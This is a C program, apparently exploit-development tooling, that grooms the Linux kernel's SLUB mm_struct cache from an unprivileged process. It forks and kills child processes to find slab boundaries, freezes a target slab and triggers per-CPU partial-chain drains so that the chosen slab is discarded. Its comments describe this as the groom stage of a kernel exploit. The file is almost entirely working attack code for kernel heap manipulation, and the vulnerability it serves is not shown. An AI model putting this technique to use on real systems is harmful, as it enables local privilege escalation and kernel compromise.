/* groom_probe2 -- pin down the exact SLUB behaviour the device groom needs,
 * with an aligned experiment instead of a 20-minute exploit attempt.
 *
 * The question: can an unprivileged process make SLUB discard a chosen
 * mm_struct slab, given that the target slab always gets frozen by its first
 * single-object free?
 *
 * The plan is the reference sequence:
 *   1. find the slab boundary exactly (fork one at a time until num_objs grows
 *      by exactly objperslab -- that object is object 0 of a fresh slab);
 *   2. fill whole slabs from there, so children[s*objper + j] is object j of
 *      slab s, and every one of those slabs is FULL;
 *   3. free exactly one object per slab -> every slab does a genuine
 *      full -> partial transition, which is what put_cpu_partial() counts;
 *   4. watch cpu_slabs: if the per-CPU chain grows past cpu_partial and drains,
 *      the frozen (and by then empty) slabs get discard_slab()ed.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <sched.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/wait.h>
#include <unistd.h>

struct mi {
	long total, slabs, objs_partial, cpu_slabs;
	int objper;
};

static long read_sys(const char *name)
{
	char path[128], buf[64];
	int fd;
	ssize_t n;
	snprintf(path, sizeof(path), "/sys/kernel/slab/mm_struct/%s", name);
	fd = open(path, O_RDONLY);
	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = 0;
	return strtol(buf, NULL, 10);
}

static int read_mi(struct mi *o)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[512];
	if (!f)
		return -1;
	while (fgets(line, sizeof(line), f)) {
		if (strncmp(line, "mm_struct ", 10) == 0) {
			char name[64];
			long act, tot;
			int sz, op, pp;
			if (sscanf(line, "%63s %ld %ld %d %d %d", name, &act, &tot,
				   &sz, &op, &pp) >= 6) {
				o->total = tot;
				o->objper = op;
				o->slabs = op ? tot / op : 0;
				o->objs_partial = read_sys("objects_partial");
				o->cpu_slabs = read_sys("cpu_slabs");
				fclose(f);
				return 0;
			}
		}
	}
	fclose(f);
	return -1;
}

static void show(const char *tag)
{
	struct mi m;
	if (read_mi(&m) != 0) {
		printf("[g2] %-30s <unreadable>\n", tag);
		return;
	}
	printf("[g2] %-30s slabs=%-3ld total=%-5ld partial=%-5ld cpu_slabs=%ld\n",
	       tag, m.slabs, m.total, m.objs_partial, m.cpu_slabs);
	fflush(stdout);
}

/* G2_STEAL: how many extra mm_struct allocations to make between the freeze
 * (the target slab's first single-object free) and the drain wave.
 *
 * Purpose: SLUB puts a freshly frozen page at the HEAD of the per-CPU partial
 * chain (mm/slub.c:2499 "page->next = oldpage"), and ___slab_alloc() pops the
 * head when it needs a new slab (mm/slub.c:2828-2831).  So one allocation that
 * needs a new slab can take the just-frozen page off the chain, and
 * unfreeze_partials() will never see it.  cpu_slabs is the observable: it goes
 * +1 on the freeze and -1 the moment the page is popped, with no drain needed.
 */
#ifndef G2_STEAL
#define G2_STEAL 0
#endif

/* G2_PREFILL: pre-freeze this many FULL slabs BEFORE the target slab's own
 * freeze.  put_cpu_partial() (mm/slub.c:2476-2488) compares the chain count
 * that exists BEFORE the new page is added, and the comparison is strict
 * ("oldpage->pobjects > s->cpu_partial"), so with the chain already at
 * G2_PREFILL the target's freeze is push G2_PREFILL+1 and ONE more push
 * drains the whole chain -- the target included.  That leaves exactly one
 * kill+waitpid between the target's freeze and the drain.
 */
#ifndef G2_PREFILL
#define G2_PREFILL 0
#endif

#define MAXKIDS 4096
static pid_t kids[MAXKIDS];
static int nkids;

static int fork_one(void)
{
	pid_t p = fork();
	if (p == 0) {
		prctl(PR_SET_PDEATHSIG, SIGKILL);
		for (;;)
			pause();
		_exit(0);
	}
	if (p < 0)
		return -1;
	kids[nkids++] = p;
	return 0;
}

static void kill_at(int idx)
{
	if (idx < 0 || idx >= nkids || kids[idx] <= 0)
		return;
	kill(kids[idx], SIGKILL);
	waitpid(kids[idx], NULL, 0);
	kids[idx] = -1;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[g2] start pid=%d uid=%d\n", (int)getpid(), (int)getuid());

	cpu_set_t set;
	CPU_ZERO(&set);
	CPU_SET(2, &set);
	if (sched_setaffinity(0, sizeof(set), &set) == 0)
		printf("[g2] pinned to cpu 2\n");

	struct rlimit rl = { 4096, 4096 };
	setrlimit(RLIMIT_NPROC, &rl);

	struct mi m;
	read_mi(&m);
	int objper = m.objper ? m.objper : 36;
	long base = m.total;
	printf("[g2] objper=%d base_total=%ld\n", objper, base);
	show("baseline");

	/* 1. boundary: keep forking until num_objs grows by exactly one slab. */
	int boundary_forks = 0;
	while (boundary_forks < 4 * objper) {
		if (fork_one() != 0)
			break;
		boundary_forks++;
		read_mi(&m);
		if (m.total >= base + objper)
			break;
	}
	printf("[g2] boundary after %d fork(s); total %ld -> %ld\n",
	       boundary_forks, base, m.total);
	if (boundary_forks >= 4 * objper) {
		printf("[g2] no rollover observed, aborting\n");
		return 1;
	}
	/* kids[boundary_forks-1] is object 0 of the fresh slab. */
	int b = boundary_forks - 1;
	show("at boundary");

	/* 2. fill NSLAB whole slabs starting at b, plus one extra slab so the last
	 * filled one is provably full. */
	const int NSLAB = 40;
	int need = NSLAB * objper;
	for (int i = 0; i < need; i++)
		if (fork_one() != 0)
			break;
	usleep(200000);
	show("after filling 40 slabs");

	/* 3. Simulate the exploit's shape:
	 *      - slab 0 is the "target": freeze it with one free, then empty it
	 *        completely, so it sits on the per-CPU chain empty and waiting;
	 *      - slabs 1..NSLAB-1 are the "seed wave": one object freed from each,
	 *        which is what pushes the chain past cpu_partial and runs
	 *        unfreeze_partials().  If slab 0 is discarded, slab 0's 32 KiB
	 *        block is gone from the cache and `slabs` drops by one. */
#if G2_PREFILL > 0
	/* Fill the per-CPU partial chain first.  Every one of these slabs is full
	 * and the target slab is still full, so the target is on no list yet. */
	for (int s = 1; s <= G2_PREFILL; s++)
		kill_at(b + s * objper + 1);
	usleep(100000);
	show("after prefill");

	kill_at(b + 1);			/* target freeze: the last push before drain */
	usleep(30000);
	show("target frozen (chain one below the drain)");

	kill_at(b + (G2_PREFILL + 1) * objper + 1);	/* this push drains */
	usleep(120000);
	show("after the single push (drain)");
#else
	kill_at(b + 1);
	usleep(50000);
	show("target: 1 free (freeze)");

#if G2_STEAL > 0
	{
		struct mi a, c;
		read_mi(&a);
		printf("[g2] STEAL: %d extra mm allocations after the freeze\n",
		       G2_STEAL);
		for (int i = 0; i < G2_STEAL; i++)
			if (fork_one() != 0)
				break;
		usleep(250000);
		show("after steal allocations");
		read_mi(&c);
		printf("[g2] STEAL: cpu_slabs %ld -> %ld (delta %ld), "
		       "slabs %ld -> %ld, total %ld -> %ld\n",
		       a.cpu_slabs, c.cpu_slabs, c.cpu_slabs - a.cpu_slabs,
		       a.slabs, c.slabs, a.total, c.total);
	}
#else
	printf("[g2] STEAL: 0 extra allocations (baseline)\n");
#endif

	for (int s = 1; s <= 20; s++) {
		char tag[64];
		kill_at(b + s * objper + 1);
		if (s % 3 == 0) {
			usleep(60000);
			snprintf(tag, sizeof(tag), "seed free, slabs done=%d", s);
			show(tag);
		}
	}
	usleep(300000);
	show("after drain 1 (target still non-empty)");

	for (int s = 21; s < NSLAB; s++)
		kill_at(b + s * objper + 1);
	usleep(300000);
	show("after drain 2 (target still non-empty)");
#endif

	/* THE decisive step: only now empty the target.  It was flushed to the
	 * node partial list by the drain while still non-empty, so its last free
	 * takes the "!new.inuse && n->nr_partial >= min_partial" path and
	 * discard_slab() runs. */
	/* j=0 is the boundary object: it must die too or the slab is never empty.
	 * (The first version of this probe forgot it and concluded, wrongly, that
	 * an empty slab on the node list still is not discarded.) */
	kill_at(b + 0);
	for (int j = 2; j < objper; j++)
		kill_at(b + j);
	usleep(300000);
	show("after emptying the target");

	/* 4. Tear the rest down and see how far the cache shrinks. */
	for (int s = 1; s < NSLAB; s++)
		for (int j = 0; j < objper; j++)
			if (j != 1)
				kill_at(b + s * objper + j);
	usleep(400000);
	show("after teardown");

	printf("[g2] done\n");
	return 0;
}
